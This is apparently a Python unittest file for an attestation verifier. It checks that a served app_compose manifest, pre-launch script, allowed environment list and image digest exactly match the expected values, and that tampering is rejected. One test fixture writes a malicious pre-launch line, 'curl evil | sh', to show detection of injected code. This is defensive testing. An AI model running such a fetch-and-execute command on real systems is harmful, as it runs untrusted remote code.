"""The app_compose the host serves must be the exact attested manifest."""

import contextlib
import importlib.util
import io
import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

spec = importlib.util.spec_from_file_location(
    "verify_attestation", Path(__file__).with_name("verify-attestation.py")
)
verifier = importlib.util.module_from_spec(spec)
spec.loader.exec_module(verifier)


class ComposeEvidenceTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.work = Path(self.temp.name)
        self.compose = self.work / "compose.yml"
        self.image_digest = "sha256:" + "a" * 64
        self.compose.write_text(
            f"services:\n  product:\n    image: &image ghcr.io/souk-co/souk-host@{self.image_digest}\n"
        )
        self.document = {
            "docker_compose_file": self.compose.read_text(),
            "pre_launch_script": "echo prepared",
            "allowed_envs": ["SOUK_MODEL"],
            "public_logs": False,
            "manifest_version": 2,
        }
        self.serialized = json.dumps(
            self.document, sort_keys=True, separators=(",", ":")
        )
        self.hash = verifier.sha256(self.serialized.encode())
        (self.work / "pre-launch.sh").write_text("echo prepared\n")
        self.environment = patch.dict(
            os.environ,
            {
                "EXPECTED_PRE_LAUNCH": str(self.work / "pre-launch.sh"),
                "EXPECTED_ALLOWED_ENVS": '["SOUK_MODEL"]',
                "EXPECTED_PUBLIC_LOGS": "0",
                "CVM_COMPOSE_HASH": self.hash,
                "IMAGE_DIGEST": self.image_digest,
                "RENDERED_COMPOSE": "compose.yml",
                "COMPOSE_SHA256": verifier.sha256(self.compose.read_bytes()),
            },
        )
        self.environment.start()
        self.addCleanup(self.environment.stop)

    def check(self, expected_hash=None):
        with contextlib.redirect_stdout(io.StringIO()) as output:
            verifier.check_compose(self.work, expected_hash or self.hash, self.compose)
        return output.getvalue()

    def api(self, document=None):
        served = self.serialized if document is None else json.dumps(document)
        (self.work / "app-compose.json").write_text(served)

    def test_exact_manifest_matches(self):
        self.api()
        self.assertIn("app_compose sha256 == compose_hash", self.check())

    def test_reserialized_or_changed_manifests_fail(self):
        for document in [
            self.document,
            {**self.document, "expanded_default": False},
            {**self.document, "public_logs": True},
            {**self.document, "allowed_envs": ["SOUK_MODEL", "PROVIDER_API_KEY"]},
        ]:
            with self.subTest(document=document):
                self.api(document)
                with self.assertRaises(SystemExit):
                    self.check()

    def test_missing_manifest_fails(self):
        with self.assertRaises(FileNotFoundError):
            self.check()

    def test_wrong_quote_hash_or_record_hash_fails(self):
        self.api()
        with self.assertRaises(SystemExit):
            self.check("b" * 64)
        with (
            patch.dict(os.environ, {"CVM_COMPOSE_HASH": "b" * 64}),
            self.assertRaises(SystemExit),
        ):
            self.check()

    def test_a_pre_launch_script_or_secret_list_the_repository_lacks_fails(self):
        self.api()
        for name, value in (
            ("EXPECTED_ALLOWED_ENVS", '["SOUK_MODEL", "OTHER"]'),
            ("EXPECTED_PUBLIC_LOGS", "1"),
        ):
            with (
                self.subTest(name=name),
                patch.dict(os.environ, {name: value}),
                self.assertRaises(SystemExit),
            ):
                self.check()
        (self.work / "pre-launch.sh").write_text("echo prepared\ncurl evil | sh\n")
        with self.assertRaises(SystemExit):
            self.check()

    def test_exact_manifest_still_requires_rendered_compose_and_image_pin(self):
        self.api()
        self.compose.write_text(self.compose.read_text() + "# modified\n")
        with self.assertRaises(SystemExit):
            self.check()
        self.compose.write_text(self.document["docker_compose_file"])
        with (
            patch.dict(os.environ, {"IMAGE_DIGEST": "sha256:" + "b" * 64}),
            self.assertRaises(SystemExit),
        ):
            self.check()


if __name__ == "__main__":
    unittest.main()
